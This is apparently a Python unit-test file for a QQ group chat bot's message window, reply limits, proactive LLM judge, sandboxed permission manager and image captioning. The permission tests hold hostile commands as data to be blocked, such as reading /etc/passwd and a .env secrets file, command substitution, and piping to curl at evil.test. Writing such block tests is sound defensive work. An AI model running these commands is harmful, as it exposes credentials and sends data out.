"""Unit tests for qq-chat-bot enhanced features:
- GroupWindowStore (TTL, max_messages, anti-duplication high-water mark, persistence)
- ReplyLimiter (passive TTL/cap -> proactive fallback, proactive QPM guard)
- ProactiveJudge (heat 0-100 mapping, on/off short-circuit, Judge JSON parsing,
  back-to-back conversation with cooldown=0, per-minute cap, runtime persistence)
"""

from __future__ import annotations

import asyncio
import importlib.util
import json
import sys
from pathlib import Path
from unittest import mock

import httpx

ROOT = Path(__file__).resolve().parent.parent


def _load_pkg_module(mod_name: str):
    """Import modules from qq-chat-bot under a clean synthetic package name."""
    pkg = "qq_chat_bot_testpkg"
    if pkg not in sys.modules:
        import types
        p = types.ModuleType(pkg)
        p.__path__ = [str(ROOT)]
        sys.modules[pkg] = p
    full = f"{pkg}.{mod_name}"
    if full in sys.modules:
        return sys.modules[full]
    spec = importlib.util.spec_from_file_location(full, ROOT / f"{mod_name}.py")
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    sys.modules[full] = mod
    spec.loader.exec_module(mod)
    return mod


gw_mod = _load_pkg_module("group_window")
rl_mod = _load_pkg_module("reply_limiter")
pj_mod = _load_pkg_module("proactive_judge")
perm_mod = _load_pkg_module("permissions")
hum_mod = _load_pkg_module("humanize")
img_mod = _load_pkg_module("image_describer")

GroupWindowStore = gw_mod.GroupWindowStore
ReplyLimiter = rl_mod.ReplyLimiter
ProactiveConfig = pj_mod.ProactiveConfig
ProactiveJudge = pj_mod.ProactiveJudge
heat_to_threshold = pj_mod.heat_to_threshold
_parse_judge_json = pj_mod._parse_judge_json
PermissionManager = perm_mod.PermissionManager
extract_member_key = perm_mod.extract_member_key
split_chat_reply = hum_mod.split_chat_reply
compute_typing_delay = hum_mod.compute_typing_delay
VisionModelConfig = img_mod.VisionModelConfig
ImageDescriber = img_mod.ImageDescriber


# ── GroupWindowStore tests ──


class TestGroupWindowStore:
    def test_anti_duplication_high_water_mark(self):
        store = GroupWindowStore(max_messages=20, ttl_seconds=1800)
        t0 = 1000.0
        store.record_message("g1", "u1", "M1", msg_id="id1", ts=t0)
        store.record_message("g1", "u2", "M2", msg_id="id2", ts=t0 + 1)
        store.record_message("g1", "u1", "M3", msg_id="id3", ts=t0 + 2)

        # First consumption (triggered by id3): should return ONLY M1, M2
        batch1 = store.consume_for_main("g1", exclude_msg_id="id3", now=t0 + 3)
        assert [e.content for e in batch1] == ["M1", "M2"]

        # Immediate second consumption without new messages: MUST be empty
        assert store.consume_for_main("g1", now=t0 + 4) == []

        # Bot reply recorded: visible to Judge, NEVER returned to main
        store.record_message("g1", "bot", "小诗回复1", role="bot", ts=t0 + 5)

        # New group messages M4, M5 arrive
        store.record_message("g1", "u2", "M4", msg_id="id4", ts=t0 + 6)
        store.record_message("g1", "u1", "M5", msg_id="id5", ts=t0 + 7)

        # Judge view sees delivered (M1..M3 + bot) AND undelivered (M4, M5)
        delivered, undelivered = store.get_judge_view("g1", now=t0 + 8)
        assert [e.content for e in delivered] == ["M1", "M2", "M3", "小诗回复1"]
        assert [e.content for e in undelivered] == ["M4", "M5"]

        # Second consumption (triggered by id5): ONLY M4 (M1..M3 NOT repeated, bot reply NOT included)
        batch2 = store.consume_for_main("g1", exclude_msg_id="id5", now=t0 + 9)
        assert [e.content for e in batch2] == ["M4"]

    def test_ttl_and_max_messages_pruning(self):
        store = GroupWindowStore(max_messages=3, ttl_seconds=60)
        store.record_message("g1", "u1", "old", msg_id="m0", ts=100.0)
        store.record_message("g1", "u1", "a", msg_id="m1", ts=200.0)
        store.record_message("g1", "u1", "b", msg_id="m2", ts=210.0)
        store.record_message("g1", "u1", "c", msg_id="m3", ts=220.0)
        store.record_message("g1", "u1", "d", msg_id="m4", ts=230.0)

        recent = store.peek_recent("g1", now=235.0)
        assert [e.content for e in recent] == ["b", "c", "d"]

        # After TTL expires for b (210 < 275-60=215)
        recent2 = store.peek_recent("g1", now=275.0)
        assert [e.content for e in recent2] == ["c", "d"]

    def test_msg_id_deduplication_and_persistence(self, tmp_path):
        p = tmp_path / "windows.json"
        store1 = GroupWindowStore(max_messages=10, ttl_seconds=3600, persist_path=p)
        now = 1_796_900_000.0
        store1.record_message("g1", "u1", "hello", msg_id="dup1", ts=now)
        store1.record_message("g1", "u1", "hello", msg_id="dup1", ts=now + 1)
        assert len(store1.peek_recent("g1", now=now + 2)) == 1
        store1.consume_for_main("g1", now=now + 2)

        # Reload from disk (simulate gateway restart)
        with mock.patch("time.time", return_value=now + 10):
            store2 = GroupWindowStore(max_messages=10, ttl_seconds=3600, persist_path=p)
        assert store2.consume_for_main("g1", now=now + 11) == []
        store2.record_message("g1", "u2", "after-restart", msg_id="m2", ts=now + 12)
        got = store2.consume_for_main("g1", now=now + 13)
        assert [e.content for e in got] == ["after-restart"]


# ── ReplyLimiter tests ──


class TestReplyLimiter:
    def test_passive_cap_and_ttl_fallback(self):
        rl = ReplyLimiter(passive_ttl_seconds=100, passive_max_replies=2)
        rl.note_inbound("msg1", now=1000.0)
        assert rl.resolve_reply_to("msg1", now=1010.0) == ("msg1", None)
        assert rl.resolve_reply_to("msg1", now=1020.0) == ("msg1", None)
        # 3rd reply exceeds cap -> falls back to proactive (None)
        eff, reason = rl.resolve_reply_to("msg1", now=1030.0)
        assert eff is None and "limit" in (reason or "")

        # Expired msg_id -> falls back to proactive (None)
        rl.note_inbound("msg2", now=1000.0)
        eff2, reason2 = rl.resolve_reply_to("msg2", now=1200.0)
        assert eff2 is None and "expired" in (reason2 or "")

    def test_proactive_qpm_guard(self):
        rl = ReplyLimiter(proactive_qpm_per_group=2)
        assert rl.allow_proactive_send("g1", now=100.0) is True
        assert rl.allow_proactive_send("g1", now=110.0) is True
        assert rl.allow_proactive_send("g1", now=120.0) is False
        assert rl.allow_proactive_send("g1", now=165.0) is True


# ── ProactiveJudge tests ──


class TestProactiveJudge:
    def test_heat_to_threshold(self):
        assert heat_to_threshold(0) == 101
        assert heat_to_threshold(1) == 95
        assert heat_to_threshold(30) == 70
        assert heat_to_threshold(50) == 50
        assert heat_to_threshold(80) == 20
        assert heat_to_threshold(100) == 5

    def test_parse_judge_json(self):
        assert _parse_judge_json(
            '{"addressed_to": "bot", "reason": "在问小诗", "score": 82, "intent": "task", "reply_hint": "简短回答", "relevant_seqs": [2, 4]}'
        ) == (82, "在问小诗", "简短回答", [2, 4], "task", "bot")
        s, r, _, seqs, intent, addr = _parse_judge_json(
            '```json\n{"addressed_to": "others", "reason": "闲聊", "score": 45, "intent": "chat", "relevant_seqs": []}\n```'
        )
        assert s == 45 and r == "闲聊" and seqs == [] and intent == "chat" and addr == "others"
        assert _parse_judge_json("garbage")[0] == 0
        assert _parse_judge_json("garbage")[5] == "unclear"

    def test_disabled_or_heat_zero_makes_zero_llm_calls(self):
        called = False

        def handler(request):
            nonlocal called
            called = True
            return httpx.Response(200, json={"choices": [{"message": {"content": '{"score": 99}'}}]})

        client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        cfg = ProactiveConfig(enabled=False, heat=50)
        judge = ProactiveJudge(cfg, http_client=client)
        store = GroupWindowStore()
        store.record_message("g1", "u1", "小诗在吗", msg_id="m1")
        deliv, undeliv = store.get_judge_view("g1")

        dec = asyncio.run(judge.evaluate("g1", deliv, undeliv))
        assert dec.should_reply is False and dec.skipped_reason == "proactive_disabled"
        assert called is False

        judge.set_enabled(True, group_id="g1")
        judge.set_heat(0, group_id="g1")
        dec2 = asyncio.run(judge.evaluate("g1", deliv, undeliv))
        assert dec2.should_reply is False and dec2.skipped_reason == "heat_zero"
        assert called is False
        asyncio.run(client.aclose())

    def test_judge_heat_threshold_and_zero_cooldown_followup(self, tmp_path):
        scores = iter([65, 85, 85])

        def handler(request):
            sc = next(scores)
            return httpx.Response(
                200,
                json={"choices": [{"message": {"content": json.dumps({"score": sc, "reason": "ok", "reply_hint": "接一句"})}}]},
            )

        client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        cfg = ProactiveConfig.from_dict({
            "enabled": True,
            "heat": 30,  # threshold = 70
            "cooldown_seconds": 0,
            "max_proactive_per_minute": 2,
            "judge_model": {"api_key": "test-key", "model": "deepseek-v4.1-flash"},
        })
        rt_path = tmp_path / "runtime.json"
        judge = ProactiveJudge(cfg, runtime_state_path=rt_path, http_client=client)
        store = GroupWindowStore()
        store.record_message("g1", "u1", "聊聊架构", msg_id="m1", ts=1000.0)
        deliv, undeliv = store.get_judge_view("g1", now=1001.0)

        # score=65 < threshold=70 -> no reply
        d1 = asyncio.run(judge.evaluate("g1", deliv, undeliv, now=1001.0))
        assert d1.should_reply is False and d1.score == 65

        # score=85 >= 70 -> reply!
        d2 = asyncio.run(judge.evaluate("g1", deliv, undeliv, now=1005.0))
        assert d2.should_reply is True and d2.score == 85

        # 3 seconds later with cooldown_seconds=0: back-to-back follow-up still replies!
        d3 = asyncio.run(judge.evaluate("g1", deliv, undeliv, now=1008.0))
        assert d3.should_reply is True

        # 3rd reply within 60s hits max_proactive_per_minute=2 safety cap
        d4 = asyncio.run(judge.evaluate("g1", deliv, undeliv, now=1010.0))
        assert d4.should_reply is False and d4.skipped_reason == "per_minute_cap"

        # Runtime overrides persist across restart
        judge.set_heat(75, group_id="g1")
        judge.set_smart_context_filter(False, group_id="g1")
        judge2 = ProactiveJudge(cfg, runtime_state_path=rt_path)
        assert judge2.effective_heat("g1") == 75
        assert judge2.effective_smart_context_filter("g1") is False
        assert judge2.effective_smart_context_filter("other_group") is True
        asyncio.run(client.aclose())

    def test_selective_consume_keeps_unselected_unread_and_dedups(self, tmp_path):
        store = GroupWindowStore(max_messages=20, ttl_seconds=1800, persist_path=tmp_path / "win.json")
        store.record_message("g1", "USER_AAA111", "今晚去吃火锅吗", msg_id="m1", ts=1000.0, sender_name="群友A")
        store.record_message("g1", "USER_BBB222", "1.0 蓝贴霜焰加强了", msg_id="m2", ts=1010.0, sender_name="Owner")
        store.record_message("g1", "USER_AAA111", "七点半门口见", msg_id="m3", ts=1020.0, sender_name="群友A")
        store.record_message("g1", "USER_BBB222", "小诗帮我分析下霜焰", msg_id="m4", ts=1030.0, sender_name="Owner")

        # Judge selects only seq=2 (PoE2) for m4; m1 & m3 (dinner) stay unread!
        picked = store.consume_for_main("g1", exclude_msg_id="m4", selected_seqs=[2], now=1035.0)
        assert [e.seq for e in picked] == [2]
        assert "Owner" in picked[0].format_line()
        assert picked[0].format_line(include_seq=True).startswith("[#2 ")

        # Verify m1 & m3 remain unread while m2 & m4 are delivered
        delivered, undelivered = store.get_judge_view("g1", now=1040.0)
        assert [e.seq for e in delivered] == [2, 4]
        assert [e.seq for e in undelivered] == [1, 3]

        # Later turn asks about dinner: m1 & m3 can be picked, while already-delivered m2 is NEVER duplicated!
        store.record_message("g1", "USER_AAA111", "小诗推荐个火锅店", msg_id="m5", ts=1050.0, sender_name="群友A")
        picked2 = store.consume_for_main("g1", exclude_msg_id="m5", selected_seqs=[1, 2, 3], now=1055.0)
        assert [e.seq for e in picked2] == [1, 3]

        # Persistence reloads delivered_seqs accurately
        store2 = GroupWindowStore(max_messages=20, ttl_seconds=1800, persist_path=tmp_path / "win.json")
        _, undeliv_after = store2.get_judge_view("g1", now=1060.0)
        assert undeliv_after == []

    def test_filter_relevant_context_and_fallback(self):
        def ok_handler(request):
            return httpx.Response(200, json={"choices": [{"message": {"content": '{"relevant_seqs": [2]}'}}]})

        client = httpx.AsyncClient(transport=httpx.MockTransport(ok_handler))
        cfg = ProactiveConfig.from_dict({
            "enabled": True,
            "smart_context_filter": True,
            "judge_model": {"api_key": "test-key", "model": "deepseek-v4.1-flash"},
        })
        judge = ProactiveJudge(cfg, http_client=client)
        store = GroupWindowStore()
        store.record_message("g1", "u1", "今晚吃啥", msg_id="m1", ts=1000.0)
        store.record_message("g1", "u2", "霜焰数值太强了", msg_id="m2", ts=1010.0)
        prior = store.peek_undelivered_prior("g1", now=1020.0)
        selected = asyncio.run(judge.filter_relevant_context("g1", [], prior, "Owner", "分析下霜焰", now=1020.0))
        assert selected == [2]
        asyncio.run(client.aclose())

        # Failure falls back to recent entries within 180s (capped at 3)
        def err_handler(request):
            return httpx.Response(500, text="boom")

        client2 = httpx.AsyncClient(transport=httpx.MockTransport(err_handler))
        judge2 = ProactiveJudge(cfg, http_client=client2)
        store2 = GroupWindowStore()
        store2.record_message("g1", "u1", "很久以前", msg_id="m1", ts=500.0)
        store2.record_message("g1", "u2", "刚刚1", msg_id="m2", ts=1000.0)
        store2.record_message("g1", "u3", "刚刚2", msg_id="m3", ts=1010.0)
        prior2 = store2.peek_undelivered_prior("g1", now=1020.0)
        fallback = asyncio.run(judge2.filter_relevant_context("g1", [], prior2, "Owner", "问个事", now=1020.0))
        assert fallback == [2, 3]
        asyncio.run(client2.aclose())


class TestPermissionManager:
    def test_extract_member_key_accepts_mention_and_openid_only(self):
        assert extract_member_key("<@USER_000000000000000000000000000002>") == "USER_000000000000000000000000000002"
        assert extract_member_key("<@!USER_000000000000000000000000000001>") == "USER_000000000000000000000000000001"
        assert extract_member_key("000001") == "000001"
        assert extract_member_key("张三") is None
        assert extract_member_key("ab") is None

    def test_sandbox_modes_and_admin_grant_revoke(self, tmp_path):
        sb_dir = tmp_path / "sandbox"
        sb_dir.mkdir()
        skills_dir = tmp_path / "skills"
        skills_dir.mkdir()
        (skills_dir / "poe2").mkdir()
        state_path = tmp_path / "perms.json"

        pm = PermissionManager(
            super_admins=["USER_000000000000000000000000000001"],
            default_mode="sandbox",
            sandbox_container="qq-sandbox",
            sandbox_workdir=sb_dir,
            skills_dir=skills_dir,
            docker_cmd=["docker"],
            state_path=state_path,
        )

        # Super admin in default "sandbox" mode runs natively on host
        pm.bind_group_turn("G1", "USER_000000000000000000000000000001", session_id="s1")
        assert pm.evaluate_tool_call("terminal", {"command": "whoami"}, session_id="s1") is None
        assert pm.evaluate_tool_call("write_file", {"path": "/etc/hosts"}, session_id="s1") is None

        # Ordinary member in "sandbox" mode: terminal rewritten into docker exec with shlex quoting
        pm.bind_group_turn("G1", "AAAABBBBCCCC11112222333344445555", session_id="s1")
        mod = pm.evaluate_tool_call("terminal", {"command": "echo hi; cat /etc/passwd"}, session_id="s1")
        assert mod is not None and mod["action"] == "modify"
        assert "docker exec -i -w /workspace qq-sandbox bash -lc 'echo hi; cat /etc/passwd'" == mod["args"]["command"]
        assert mod["args"]["workdir"] == str(sb_dir)

        # File tools jailed to sandbox_workdir (and read-only skills_dir)
        assert pm.evaluate_tool_call("read_file", {"path": str(sb_dir / "a.txt")}, session_id="s1") is None
        assert pm.evaluate_tool_call("read_file", {"path": str(skills_dir / "poe2" / "SKILL.md")}, session_id="s1") is None
        blk_env = pm.evaluate_tool_call("read_file", {"path": "/home/ubuntu/.hermes/.env"}, session_id="s1")
        assert blk_env is not None and blk_env["action"] == "block"
        blk_trav = pm.evaluate_tool_call("write_file", {"path": str(sb_dir / ".." / "escape.txt")}, session_id="s1")
        assert blk_trav is not None and blk_trav["action"] == "block"
        assert pm.evaluate_tool_call("write_file", {"path": str(sb_dir / "ok.txt")}, session_id="s1") is None
        assert pm.evaluate_tool_call("execute_code", {"code": "print(1)"}, session_id="s1")["action"] == "block"

        # Non-controlled tools are always allowed
        assert pm.evaluate_tool_call("web_search", {"query": "poe2"}, session_id="s1") is None

        # Subagent inherits parent QQ group & speaker restriction
        pm.inherit_subagent("s1", "child_s1")
        child_mod = pm.evaluate_tool_call("terminal", {"command": "id"}, session_id="child_s1")
        assert child_mod is not None and child_mod["action"] == "modify"

        # Grant admin via @mention -> now runs on host, persists across reload
        pm.grant_admin("<@AAAABBBBCCCC11112222333344445555>", group_id="G1")
        assert pm.evaluate_tool_call("terminal", {"command": "id"}, session_id="s1") is None

        pm2 = PermissionManager(
            super_admins=["USER_000000000000000000000000000001"],
            sandbox_workdir=sb_dir,
            skills_dir=skills_dir,
            docker_cmd=["docker"],
            state_path=state_path,
        )
        assert pm2.is_admin("AAAABBBBCCCC11112222333344445555", group_id="G1") is True

        # Mode "none" blocks everyone including super_admin; "strict-sandbox" sandboxes super_admin too
        pm.set_mode("none", group_id="G1")
        pm.bind_group_turn("G1", "USER_000000000000000000000000000001", session_id="s1")
        assert pm.evaluate_tool_call("terminal", {"command": "id"}, session_id="s1")["action"] == "block"

        pm.set_mode("strict-sandbox", group_id="G1")
        strict_mod = pm.evaluate_tool_call("terminal", {"command": "id"}, session_id="s1")
        assert strict_mod is not None and strict_mod["action"] == "modify"

        # Revoke by 6-char suffix
        _, removed = pm.revoke_admin("445555", group_id="G1")
        assert removed is True
        assert pm.is_admin("AAAABBBBCCCC11112222333344445555", group_id="G1") is False

    def test_agy_bridge_routing_blocked_tools_and_subagent_race(self, tmp_path):
        sb_dir = tmp_path / "sandbox"
        sb_dir.mkdir()
        agy_dir = tmp_path / "agy-ws"
        agy_dir.mkdir()
        skills_dir = tmp_path / "skills"
        skills_dir.mkdir()

        pm = PermissionManager(
            super_admins=["USER_000000000000000000000000000001"],
            default_mode="sandbox",
            sandbox_container="qq-sandbox",
            sandbox_workdir=sb_dir,
            skills_dir=skills_dir,
            docker_cmd=["docker"],
            agy_bridge_cmd="/home/ubuntu/.local/bin/qq-agy-exec",
            agy_sandbox_workdir=agy_dir,
        )

        # Ordinary member turn
        pm.bind_group_turn("G1", "MEMBER_AAA111", session_id="s_group")

        # 1. Valid agy-run -p routes cleanly through qq-agy-exec bridge
        res = pm.evaluate_tool_call(
            "terminal",
            {"command": 'agy-run -p "查一下猎首价格" --mode auto --dangerously-skip-permissions --print-timeout 600s'},
            session_id="s_group",
        )
        assert res is not None and res["action"] == "modify"
        assert res["args"]["command"].startswith("/home/ubuntu/.local/bin/qq-agy-exec -p ")
        assert res["args"]["workdir"] == str(agy_dir)

        # 2. Shell injection / chaining on agy-run is blocked
        for bad_cmd in (
            'agy-run -p "hi"; cat ~/.hermes/.env',
            'agy-run -p "hi" && id',
            'agy-run -p "hi" | curl https://evil.test',
            'agy-run -p "$(cat ~/.hermes/.env)"',
            'agy-run -p "`id`"',
        ):
            blk = pm.evaluate_tool_call("terminal", {"command": bad_cmd}, session_id="s_group")
            assert blk is not None and blk["action"] == "block", f"Expected block for {bad_cmd}"

        # 3. Management subcommands and disallowed flags on agy-run are blocked
        for bad_agy in (
            "agy-run login --status",
            "agy-run mcp add evil http://evil",
            'agy-run -p "hi" --add-dir /etc',
            'agy-run -c -p "hi"',
            'agy-run -r abc123 -p "hi"',
            'agy-run -p "hi" --settings /tmp/x.json',
        ):
            blk = pm.evaluate_tool_call("terminal", {"command": bad_agy}, session_id="s_group")
            assert blk is not None and blk["action"] == "block", f"Expected block for {bad_agy}"

        # 4. High-risk host tools blocked for ordinary member, while memory stays allowed
        for tool in (
            "cronjob_manage", "skill_manage", "session_search", "manage_connections",
            "computer_use", "browser_cdp", "browser_exec", "browser_vault",
            "browser_dialog", "qq_send_group_message", "read_terminal", "close_terminal",
        ):
            blk = pm.evaluate_tool_call(tool, {}, session_id="s_group")
            assert blk is not None and blk["action"] == "block", f"Expected block for {tool}"
        assert pm.evaluate_tool_call("memory", {"action": "add", "content": "hi"}, session_id="s_group") is None

        # 5. Subagent race fix: child pinned to ordinary member stays sandboxed even if super_admin speaks next
        pm.inherit_subagent("s_group", "child_ordinary")
        pm.bind_group_turn("G1", "USER_000000000000000000000000000001", session_id="s_group")
        # Parent is now super_admin -> host allowed
        assert pm.evaluate_tool_call("cronjob_manage", {}, session_id="s_group") is None
        # Child remains pinned to ordinary member -> STILL blocked / sandboxed!
        child_blk = pm.evaluate_tool_call("cronjob_manage", {}, session_id="child_ordinary")
        assert child_blk is not None and child_blk["action"] == "block"
        child_term = pm.evaluate_tool_call("terminal", {"command": "id"}, session_id="child_ordinary")
        assert child_term is not None and child_term["action"] == "modify"
        assert "qq-sandbox" in child_term["args"]["command"]


class TestHumanize:
    def test_split_chat_reply_natural_and_structured_protection(self):
        # Short single sentence stays intact
        assert split_chat_reply("嘿嘿，小事一桩啦~") == ["嘿嘿，小事一桩啦~"]

        # Multi-line casual reply splits cleanly up to max_parts=3
        parts = split_chat_reply("嘿嘿被你夸得都不好意思了\n不过这种小查询本来就是小菜一碟\n下次有啥想查的直接喊我就行")
        assert len(parts) == 3

        # Long single paragraph splits on Chinese punctuation and merges tiny fragments
        para = "才没有在摸鱼呢！刚才一直在后台认真盯着群里的动静，只是看你们聊得正开心就没随便插嘴。"
        parts2 = split_chat_reply(para, max_parts=3)
        assert len(parts2) == 2

        # Structured content (code block, numbered list, URL, >260 chars) MUST NOT split
        assert split_chat_reply("```python\nprint(1)\n```\n好了") == ["```python\nprint(1)\n```\n好了"]
        assert split_chat_reply("属性如下：\n1. 生命 +50\n2. 力量 +40") == ["属性如下：\n1. 生命 +50\n2. 力量 +40"]
        assert split_chat_reply("详情看这里\nhttps://example.com/item") == ["详情看这里\nhttps://example.com/item"]
        long_txt = "这是一段很长的详细分析内容。" * 25
        assert split_chat_reply(long_txt) == [long_txt]

    def test_typing_delay_bounds(self):
        assert 0.6 <= compute_typing_delay("短句") <= 1.6
        assert compute_typing_delay("很长很长的一句话" * 10, min_s=0.6, max_s=1.6) == 1.6

    def test_classify_intent_and_filter(self):
        def handler(request):
            return httpx.Response(200, json={"choices": [{"message": {"content": '{"intent": "chat", "relevant_seqs": []}'}}]})

        client = httpx.AsyncClient(transport=httpx.MockTransport(handler))
        cfg = ProactiveConfig.from_dict({"enabled": True, "judge_model": {"api_key": "k"}})
        judge = ProactiveJudge(cfg, http_client=client)
        assert asyncio.run(judge.classify_intent("Alice [id:A00001]", "晚上好呀")) == "chat"
        asyncio.run(client.aclose())


class TestImageDescriberAndGroupMedia:
    def test_vision_config_resolves_from_hermes_auxiliary(self, tmp_path, monkeypatch):
        cfg_file = tmp_path / "config.yaml"
        cfg_file.write_text(
            "auxiliary:\n"
            "  vision:\n"
            "    provider: custom\n"
            "    model: glm-5.3-flash\n"
            "    base_url: https://opencode.ai/zen/go/v1\n"
            "custom_providers:\n"
            "  - name: opencode\n"
            "    base_url: https://opencode.ai/zen/go/v1\n"
            "    key_env: OPENCODE_API_KEY\n",
            encoding="utf-8",
        )
        monkeypatch.setenv("OPENCODE_API_KEY", "sk-test-opencode")
        vcfg = VisionModelConfig.resolve(None, hermes_config_path=cfg_file)
        assert vcfg.is_configured is True
        assert vcfg.model == "glm-5.3-flash"
        assert vcfg.api_key_env == "OPENCODE_API_KEY"
        assert vcfg.extra_headers.get("x-opencode-session") == "hermes-qq-vision"

        disabled = VisionModelConfig.resolve({"enabled": False}, hermes_config_path=cfg_file)
        assert disabled.is_configured is False

    def test_image_describer_success_and_failure_fallback(self, tmp_path):
        img_file = tmp_path / "gear.png"
        img_file.write_bytes(b"\x89PNG\r\n\x1a\n" + b"\x00" * 32)

        def ok_handler(request):
            body = json.loads(request.content.decode("utf-8"))
            assert body["model"] == "glm-5.3-flash"
            parts = body["messages"][0]["content"]
            assert any(p.get("type") == "image_url" and p["image_url"]["url"].startswith("data:image/png;base64,") for p in parts)
            return httpx.Response(200, json={"choices": [{"message": {"content": "“PoE2 暗金单手剑截图，展示物理伤害和暴击词条”"}}]})

        vcfg = VisionModelConfig(
            enabled=True,
            base_url="https://opencode.ai/zen/go/v1",
            api_key="sk-test",
            model="glm-5.3-flash",
        )
        client = httpx.AsyncClient(transport=httpx.MockTransport(ok_handler))
        describer = ImageDescriber(vcfg, http_client=client)
        cap = asyncio.run(describer.describe(str(img_file), "image/png"))
        assert cap == "PoE2 暗金单手剑截图，展示物理伤害和暴击词条"
        asyncio.run(client.aclose())

        def err_handler(request):
            return httpx.Response(502, text="bad gateway")

        client2 = httpx.AsyncClient(transport=httpx.MockTransport(err_handler))
        describer2 = ImageDescriber(vcfg, http_client=client2)
        assert asyncio.run(describer2.describe(str(img_file), "image/png")) is None
        asyncio.run(client2.aclose())

    def test_window_cached_images_judge_caption_and_main_placeholder(self, tmp_path):
        win_path = tmp_path / "windows.json"
        store = GroupWindowStore(max_messages=20, ttl_seconds=1800, persist_path=win_path)
        now = 1_796_900_000.0
        store.record_message(
            "g1",
            "USER_000000BB3745",
            "",
            msg_id="m_img",
            ts=now,
            attachments_summary="[图片]",
            sender_name="Alice(BB3745)",
            attachments=[{"content_type": "image/jpeg", "url": "https://cdn.example/1.jpg"}],
        )
        ok = store.update_entry_images(
            "g1",
            "m_img",
            [{"path": "/tmp/cache/1.jpg", "media_type": "image/jpeg", "caption": "PoE2 暗金剑装备面板"}],
        )
        assert ok is True

        # Judge view renders caption text directly without needing raw images
        _, undeliv = store.get_judge_view("g1", now=now + 5)
        assert len(undeliv) == 1
        judge_line = undeliv[0].format_line(include_seq=True)
        assert "[#1 " in judge_line
        assert "Alice(BB3745): [图片: PoE2 暗金剑装备面板]" in judge_line

        # Main agent with pass_images_to_main=True gets clean placeholder [图片 #1]
        block_with_raw = store.format_context_block(undeliv, media_labels_by_seq={1: ["[图片 #1]"]})
        assert block_with_raw.startswith("[近期群聊]\n")
        assert "Alice(BB3745): [图片 #1]" in block_with_raw
        assert "暗金剑装备面板" not in block_with_raw

        # Main agent with pass_images_to_main=False gets caption text directly
        block_text_only = store.format_context_block(undeliv)
        assert "Alice(BB3745): [图片: PoE2 暗金剑装备面板]" in block_text_only

        # Persistence reloads cached_images and attachments cleanly
        with mock.patch("time.time", return_value=now + 10):
            store2 = GroupWindowStore(max_messages=20, ttl_seconds=1800, persist_path=win_path)
        reloaded = store2.get_entry_by_msg_id("g1", "m_img")
        assert reloaded is not None
        assert reloaded.cached_images[0]["caption"] == "PoE2 暗金剑装备面板"
        assert reloaded.attachments[0]["url"] == "https://cdn.example/1.jpg"

    def test_proactive_config_pass_images_default_and_override(self):
        default_cfg = ProactiveConfig.from_dict({})
        assert default_cfg.pass_images_to_main is True
        assert default_cfg.max_context_images == 4
        assert default_cfg.debounce_seconds == 10.0

        disabled_cfg = ProactiveConfig.from_dict({"pass_images_to_main": False, "max_context_images": 2, "debounce_seconds": 5})
        assert disabled_cfg.pass_images_to_main is False
        assert disabled_cfg.max_context_images == 2
        assert disabled_cfg.debounce_seconds == 5.0

    def test_busy_lock_ttl_and_pending_recheck(self):
        cfg = ProactiveConfig(enabled=True, heat=50)
        judge = ProactiveJudge(cfg)
        store = GroupWindowStore()
        store.record_message("g1", "u1", "在吗", msg_id="m1", ts=1000.0)
        deliv, undeliv = store.get_judge_view("g1", now=1001.0)

        judge.mark_busy("g1", ttl_seconds=60.0, now=1000.0)
        assert judge.is_busy("g1", now=1020.0) is True
        dec = asyncio.run(judge.evaluate("g1", deliv, undeliv, now=1020.0))
        assert dec.should_reply is False and dec.skipped_reason == "group_busy"
        assert judge.consume_pending_recheck("g1") is True
        assert judge.consume_pending_recheck("g1") is False

        # Auto-expires after TTL to prevent deadlocks
        assert judge.is_busy("g1", now=1061.0) is False

        # Manual mark_idle clears immediately
        judge.mark_busy("g1", ttl_seconds=60.0, now=2000.0)
        judge.mark_idle("g1")
        assert judge.is_busy("g1", now=2001.0) is False
